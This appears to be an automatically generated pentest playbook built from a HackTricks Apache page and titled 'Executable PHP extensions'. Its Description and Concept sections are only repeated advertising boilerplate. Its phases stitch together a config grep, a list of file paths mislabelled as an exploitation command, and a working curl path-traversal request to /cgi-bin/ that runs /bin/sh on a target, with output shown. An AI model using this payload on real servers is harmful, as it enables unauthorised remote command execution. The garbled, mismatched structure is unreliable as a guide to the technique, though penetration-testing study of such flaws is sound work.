# Executable PHP extensions

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FA243079625FEFE1`
> Repository: shishirsub10/hacktricks
> Original path: network-services-pentesting/pentesting-web/apache.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-web/apache.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos.

## Concept

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @carlospolopm. Share your hacking tricks by submitting PRs to the HackTricks and HackTricks Cloud github repos.

## Objective

Reproduce the documented solution for Executable PHP extensions and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

curl

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
grep -R -B1 "httpd-php" /etc/apache2
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
/etc/apache2/mods-available/php5.conf
/etc/apache2/mods-enabled/php5.conf
/etc/apache2/mods-available/php7.3.conf
/etc/apache2/mods-enabled/php7.3.conf
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
curl http://{target_ip}/cgi-bin/.%2e/.%2e/.%2e/.%2e/.%2e/bin/sh --data 'echo Content-Type: text/plain; echo; id; uname'
uid=1(daemon) gid=1(daemon) groups=1(daemon)
Linux
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `network-services-pentesting/pentesting-web/apache.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/pentesting-web/apache.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
